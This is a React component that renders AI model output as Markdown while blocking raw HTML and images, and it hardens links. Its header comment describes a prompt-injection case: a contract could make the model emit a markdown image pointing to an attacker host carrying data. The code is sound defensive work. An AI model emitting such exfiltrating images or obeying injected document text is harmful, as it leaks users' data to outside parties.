// Renders model output (Markdown) safely.
//
// WHY not dangerouslySetInnerHTML: model output is untrusted text. A contract
// containing a prompt injection could make the model emit HTML or an image
// like ![x](https://attacker.com/?data=...), which would leak data the moment
// the browser loads it. react-markdown never renders raw HTML (skipHtml), and
// we additionally drop images and make links open safely (Day 16, OWASP LLM05).
import ReactMarkdown from "react-markdown";

export default function Markdown({ children }: { children: string }) {
  return (
    <div className="markdown">
      <ReactMarkdown
        skipHtml
        disallowedElements={["img"]}
        components={{
          a: ({ href, children: text }) => (
            <a href={href} target="_blank" rel="noopener noreferrer nofollow">
              {text}
            </a>
          ),
        }}
      >
        {children}
      </ReactMarkdown>
    </div>
  );
}
